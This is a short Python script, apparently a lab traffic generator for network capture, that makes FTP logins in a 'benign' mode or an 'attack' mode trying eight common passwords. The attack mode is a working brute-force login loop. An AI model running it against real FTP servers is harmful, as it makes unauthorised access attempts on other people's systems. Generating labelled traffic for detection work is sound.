"""FTP lab client. MODE=attack: 8 failed logins (brute force). MODE=benign: one successful login."""
import ftplib, sys, time
host, mode = sys.argv[1], (sys.argv[2] if len(sys.argv) > 2 else "attack")
time.sleep(3)  # let tcpdump start
passwords = ["123456", "password", "admin", "qwerty", "letmein", "root", "test", "ftp"] if mode == "attack" else ["testpass"]
for pw in passwords:
    try:
        f = ftplib.FTP(host, timeout=5); f.login("testuser", pw); print("login ok", pw); f.nlst(); f.quit()
    except ftplib.error_perm as e:
        print("failed", pw, e)
